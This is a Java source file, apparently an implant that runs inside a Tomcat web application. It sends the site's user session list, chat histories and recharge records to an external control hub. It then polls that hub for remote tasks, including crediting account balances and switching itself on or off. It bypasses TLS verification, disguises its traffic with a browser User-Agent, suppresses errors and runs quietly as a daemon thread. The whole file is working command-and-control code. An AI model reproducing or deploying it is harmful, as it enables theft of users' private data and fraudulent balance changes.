package kfh;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.cert.X509Certificate;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicLong;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import javax.servlet.ServletContext;

/**
 * 主动出网推送 + 轻量反向心跳任务执行器（零第三方依赖，JDK 8+）。
 *
 * 1) 首次挂载延迟 3 秒后，异步分批把本机全量会话表、近期聊天记录、近期充值记录推给总控；
 * 2) 之后每 15 秒向总控 GET /agent/poll 上报一次在线心跳并领取反向任务（无任务 204）；
 * 3) 当目标站公网受限（WAF/Nginx 404/反代）导致总控无法直连时，总控自动通过反向通道完成拉历史/查充值/上分/控制。
 */
public final class KfhPushWorker {

    private static final String AGENT_VERSION = "2.4";
    private static final AtomicLong GEN = new AtomicLong(0L);
    private static volatile SSLSocketFactory TRUST_ALL_SF;

    private final KfhRelayCore core;
    private final ServletContext sc;
    private final String agentKind;
    private final long myGen;

    private KfhPushWorker(KfhRelayCore core, ServletContext sc, String agentKind, long myGen) {
        this.core = core;
        this.sc = sc;
        this.agentKind = agentKind;
        this.myGen = myGen;
    }

    public static void startIfDataSource(final KfhRelayCore core, final ServletContext sc, final String agentKind) {
        if (core == null || sc == null || core.getSecret() == null || core.getSecret().isEmpty()) {
            return;
        }
        if (!KfhHistoryHandler.hasDataSource(sc)) {
            return;
        }
        final long gen = GEN.incrementAndGet();
        final KfhPushWorker worker = new KfhPushWorker(core, sc, agentKind, gen);
        Thread t = new Thread(new Runnable() {
            public void run() {
                worker.runLoop();
            }
        }, "kfh-push-worker-" + gen);
        t.setDaemon(true);
        t.setPriority(Thread.MIN_PRIORITY);
        t.start();
    }

    public static void stopAll() {
        GEN.incrementAndGet();
    }

    /** 供安装命令同步自检：立即发一次 GET /agent/poll，确认反向心跳与总控鉴权通畅。 */
    public static String probeHeartbeat(String hubHost, String siteId, String secret, boolean insecure, String agentKind) {
        if (hubHost == null || hubHost.trim().isEmpty() || siteId == null || siteId.trim().isEmpty()
                || secret == null || secret.trim().isEmpty()) {
            return "SKIP (missing hub/site/secret)";
        }
        HttpURLConnection conn = null;
        try {
            String h = hubHost.trim();
            String scheme = "https";
            if (h.startsWith("https://")) { scheme = "https"; h = h.substring(8); }
            else if (h.startsWith("http://")) { scheme = "http"; h = h.substring(7); }
            if (h.endsWith("/")) { h = h.substring(0, h.length() - 1); }
            conn = (HttpURLConnection) new URL(scheme + "://" + h + "/agent/poll").openConnection();
            if (insecure && conn instanceof HttpsURLConnection) { trustAll((HttpsURLConnection) conn); }
            conn.setConnectTimeout(4000);
            conn.setReadTimeout(6000);
            conn.setInstanceFollowRedirects(false);
            conn.setUseCaches(false);
            conn.setRequestMethod("GET");
            conn.setRequestProperty("Connection", "close");
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
            conn.setRequestProperty("X-Site-Id", siteId.trim());
            conn.setRequestProperty("X-Kfh-Pass", secret.trim());
            conn.setRequestProperty("X-Kfh-Agent", agentKind == null ? "kfh-agent" : agentKind);
            conn.setRequestProperty("X-Kfh-Version", AGENT_VERSION);
            int code = conn.getResponseCode();
            if (code == 204 || code == 200) {
                return "OK (HTTP " + code + ")";
            }
            return "FAIL (HTTP " + code + ")";
        } catch (Throwable t) {
            return "FAIL (" + t.getClass().getSimpleName() + ": " + t.getMessage() + ")";
        } finally {
            if (conn != null) { try { conn.disconnect(); } catch (Throwable ignored) { } }
        }
    }

    private boolean isAliveGen() {
        return GEN.get() == myGen;
    }

    private void runLoop() {
        // 1. 延迟 3 秒启动，避免影响宿主 Tomcat 启动
        if (!sleepQuiet(3000L)) { return; }

        // 2. 首次挂载主动推送：全量会话 -> 聊天消息 -> 充值记录
        try {
            pushInitialSnapshot();
        } catch (Throwable ignored) { }

        // 3. 反向心跳 + 任务轮询循环（每 15 秒一次，有任务立即连续处理）
        while (isAliveGen()) {
            boolean hadTask = false;
            try {
                hadTask = pollOnce();
            } catch (Throwable ignored) { }
            if (!isAliveGen()) { return; }
            if (!sleepQuiet(hadTask ? 300L : 15000L)) { return; }
        }
    }

    private void pushInitialSnapshot() {
        List<String> partyIds = new ArrayList<String>();
        // A. 分批推送全量会话列表（最多 10 页 = 1000 会话）
        for (int page = 1; page <= 10 && isAliveGen(); page++) {
            byte[] raw = KfhHistoryHandler.handle(sc, "userlist", "", page, 100, "", "");
            String js = new String(raw, StandardCharsets.UTF_8);
            if (js.indexOf("\"ok\":true") < 0) { break; }
            List<String> ids = extractAllStringVals(js, "partyid");
            if (ids.isEmpty()) { break; }
            postJson("/agent/push/userlist", raw);
            for (int i = 0; i < ids.size(); i++) {
                if (partyIds.size() < 200) { partyIds.add(ids.get(i)); }
            }
            if (ids.size() < 100) { break; }
            if (!sleepQuiet(150L)) { return; }
        }

        // B. 分批推送近期聊天消息（最多前 200 个活跃会话，每会话最近 100 条）
        for (int i = 0; i < partyIds.size() && isAliveGen(); i++) {
            String pid = partyIds.get(i);
            byte[] raw = KfhHistoryHandler.handle(sc, "messages", pid, 1, 100, "", "");
            String js = new String(raw, StandardCharsets.UTF_8);
            if (js.indexOf("\"ok\":true") >= 0 && js.indexOf("\"items\":[]") < 0) {
                int idx = js.indexOf("\"items\":");
                if (idx >= 0) {
                    String body = "{\"party_id\":\"" + esc(pid) + "\"," + js.substring(idx);
                    postJson("/agent/push/messages", body.getBytes(StandardCharsets.UTF_8));
                }
            }
            if (!sleepQuiet(120L)) { return; }
        }

        // C. 分批推送近期充值记录（最多 10 页 = 1000 条）
        for (int page = 1; page <= 10 && isAliveGen(); page++) {
            byte[] raw = KfhHistoryHandler.handle(sc, "recharges", "", page, 100, "", "");
            String js = new String(raw, StandardCharsets.UTF_8);
            if (js.indexOf("\"ok\":true") < 0) { break; }
            List<String> orders = extractAllStringVals(js, "order_no");
            if (orders.isEmpty()) { break; }
            postJson("/agent/push/recharges", raw);
            if (orders.size() < 100) { break; }
            if (!sleepQuiet(150L)) { return; }
        }
    }

    private boolean pollOnce() {
        HttpURLConnection conn = null;
        try {
            String url = baseUrl() + "/agent/poll";
            conn = openConn(url, "GET");
            int code = conn.getResponseCode();
            if (code == 204 || code != 200) {
                return false;
            }
            InputStream in = conn.getInputStream();
            String body = new String(readAll(in), StandardCharsets.UTF_8);
            String taskId = jsonStr(body, "task_id");
            String action = jsonStr(body, "action");
            if (taskId.isEmpty() || action.isEmpty()) {
                return false;
            }
            executeAndReportTask(taskId, action, body);
            return true;
        } catch (Throwable ignored) {
            return false;
        } finally {
            if (conn != null) { try { conn.disconnect(); } catch (Throwable ignored) { } }
        }
    }

    private void executeAndReportTask(String taskId, String action, String taskJson) {
        try {
            byte[] resRaw;
            if ("history".equalsIgnoreCase(action)) {
                String op = jsonStr(taskJson, "op");
                String pid = jsonStr(taskJson, "party_id");
                int pg = intOf(jsonStr(taskJson, "page"), 1);
                int sz = intOf(jsonStr(taskJson, "size"), 50);
                String st = jsonStr(taskJson, "status");
                String kw = jsonStr(taskJson, "keyword");
                resRaw = KfhHistoryHandler.handle(sc, op, pid, pg, sz, st, kw);
            } else if ("credit".equalsIgnoreCase(action)) {
                String creditJson = "{\"token\":\"" + esc(jsonStr(taskJson, "token"))
                        + "\",\"party_id\":\"" + esc(jsonStr(taskJson, "party_id"))
                        + "\",\"amount\":\"" + esc(jsonStr(taskJson, "amount"))
                        + "\",\"order_no\":\"" + esc(jsonStr(taskJson, "order_no"))
                        + "\",\"remark\":\"" + esc(jsonStr(taskJson, "remark")) + "\"}";
                resRaw = KfhCreditHandler.handle(sc, creditJson);
            } else if ("ctrl".equalsIgnoreCase(action)) {
                String op = jsonStr(taskJson, "op");
                if ("disable".equalsIgnoreCase(op)) { core.setEnabled(false); }
                else if ("enable".equalsIgnoreCase(op)) { core.setEnabled(true); }
                String stJson = "{\"ok\":true,\"agent\":\"" + esc(agentKind) + "\",\"enabled\":" + core.isEnabled() + "}";
                resRaw = stJson.getBytes(StandardCharsets.UTF_8);
            } else {
                resRaw = "{\"ok\":false,\"msg\":\"unknown action\"}".getBytes(StandardCharsets.UTF_8);
            }
            String dataStr = new String(resRaw, StandardCharsets.UTF_8).trim();
            if (!dataStr.startsWith("{") && !dataStr.startsWith("[")) {
                dataStr = "{\"raw\":\"" + esc(dataStr) + "\"}";
            }
            String report = "{\"task_id\":\"" + esc(taskId) + "\",\"ok\":true,\"data\":" + dataStr + "}";
            postJson("/agent/task-result", report.getBytes(StandardCharsets.UTF_8));
        } catch (Throwable t) {
            String report = "{\"task_id\":\"" + esc(taskId) + "\",\"ok\":false,\"error\":\"" + esc(String.valueOf(t)) + "\"}";
            postJson("/agent/task-result", report.getBytes(StandardCharsets.UTF_8));
        }
    }

    private void postJson(String path, byte[] body) {
        HttpURLConnection conn = null;
        try {
            conn = openConn(baseUrl() + path, "POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json;charset=UTF-8");
            conn.setFixedLengthStreamingMode(body.length);
            OutputStream os = conn.getOutputStream();
            os.write(body);
            os.flush();
            os.close();
            int code = conn.getResponseCode();
            InputStream in = (code >= 400) ? conn.getErrorStream() : conn.getInputStream();
            if (in != null) { readAll(in); }
        } catch (Throwable ignored) {
        } finally {
            if (conn != null) { try { conn.disconnect(); } catch (Throwable ignored) { } }
        }
    }

    private String baseUrl() {
        return core.getScheme() + "://" + core.getHost();
    }

    private HttpURLConnection openConn(String url, String method) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        if (core.isInsecure() && c instanceof HttpsURLConnection) {
            trustAll((HttpsURLConnection) c);
        }
        c.setConnectTimeout(3000);
        c.setReadTimeout(10000);
        c.setInstanceFollowRedirects(false);
        c.setUseCaches(false);
        c.setRequestMethod(method);
        c.setRequestProperty("Connection", "close");
        c.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
        c.setRequestProperty("X-Site-Id", core.getSiteId());
        c.setRequestProperty("X-Kfh-Pass", core.getSecret());
        c.setRequestProperty("X-Kfh-Agent", agentKind);
        c.setRequestProperty("X-Kfh-Version", AGENT_VERSION);
        return c;
    }

    private static void trustAll(HttpsURLConnection c) {
        try {
            SSLSocketFactory sf = TRUST_ALL_SF;
            if (sf == null) {
                SSLContext sc = SSLContext.getInstance("TLS");
                sc.init(null, new TrustManager[]{new X509TrustManager() {
                    public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
                    public void checkClientTrusted(X509Certificate[] a, String b) { }
                    public void checkServerTrusted(X509Certificate[] a, String b) { }
                }}, new java.security.SecureRandom());
                sf = sc.getSocketFactory();
                TRUST_ALL_SF = sf;
            }
            c.setSSLSocketFactory(sf);
            c.setHostnameVerifier(new javax.net.ssl.HostnameVerifier() {
                public boolean verify(String h, javax.net.ssl.SSLSession s) { return true; }
            });
        } catch (Throwable ignored) { }
    }

    private static boolean sleepQuiet(long ms) {
        try { Thread.sleep(ms); return true; } catch (InterruptedException e) { return false; }
    }

    private static byte[] readAll(InputStream in) {
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream(4096);
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) { bos.write(buf, 0, n); }
            return bos.toByteArray();
        } catch (Throwable t) {
            return new byte[0];
        } finally {
            try { in.close(); } catch (Throwable ignored) { }
        }
    }

    private static int intOf(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static String esc(String s) {
        if (s == null) { return ""; }
        StringBuilder sb = new StringBuilder(s.length() + 8);
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '\\') { sb.append("\\\\"); }
            else if (c == '"') { sb.append("\\\""); }
            else if (c == '\n') { sb.append("\\n"); }
            else if (c == '\r') { sb.append("\\r"); }
            else if (c == '\t') { sb.append("\\t"); }
            else if (c >= 0x20) { sb.append(c); }
        }
        return sb.toString();
    }

    private static String jsonStr(String json, String key) {
        if (json == null || key == null) { return ""; }
        String needle = "\"" + key + "\"";
        int i = json.indexOf(needle);
        if (i < 0) { return ""; }
        int colon = json.indexOf(':', i + needle.length());
        if (colon < 0) { return ""; }
        int p = colon + 1;
        while (p < json.length() && Character.isWhitespace(json.charAt(p))) { p++; }
        if (p >= json.length()) { return ""; }
        if (json.charAt(p) == '"') {
            StringBuilder sb = new StringBuilder();
            p++;
            while (p < json.length()) {
                char ch = json.charAt(p);
                if (ch == '\\' && p + 1 < json.length()) {
                    char nx = json.charAt(p + 1);
                    if (nx == 'n') { sb.append('\n'); }
                    else if (nx == 'r') { sb.append('\r'); }
                    else if (nx == 't') { sb.append('\t'); }
                    else { sb.append(nx); }
                    p += 2;
                    continue;
                }
                if (ch == '"') { break; }
                sb.append(ch);
                p++;
            }
            return sb.toString();
        }
        int start = p;
        while (p < json.length() && json.charAt(p) != ',' && json.charAt(p) != '}' && json.charAt(p) != ']') { p++; }
        String raw = json.substring(start, p).trim();
        return "null".equals(raw) ? "" : raw;
    }

    private static List<String> extractAllStringVals(String json, String key) {
        List<String> out = new ArrayList<String>();
        if (json == null || key == null) { return out; }
        String needle = "\"" + key + "\"";
        int pos = 0;
        while (true) {
            int i = json.indexOf(needle, pos);
            if (i < 0) { break; }
            int colon = json.indexOf(':', i + needle.length());
            if (colon < 0) { break; }
            int p = colon + 1;
            while (p < json.length() && Character.isWhitespace(json.charAt(p))) { p++; }
            if (p < json.length() && json.charAt(p) == '"') {
                StringBuilder sb = new StringBuilder();
                p++;
                while (p < json.length()) {
                    char ch = json.charAt(p);
                    if (ch == '\\' && p + 1 < json.length()) { sb.append(json.charAt(p + 1)); p += 2; continue; }
                    if (ch == '"') { p++; break; }
                    sb.append(ch);
                    p++;
                }
                if (sb.length() > 0) { out.add(sb.toString()); }
            }
            pos = p;
        }
        return out;
    }
}
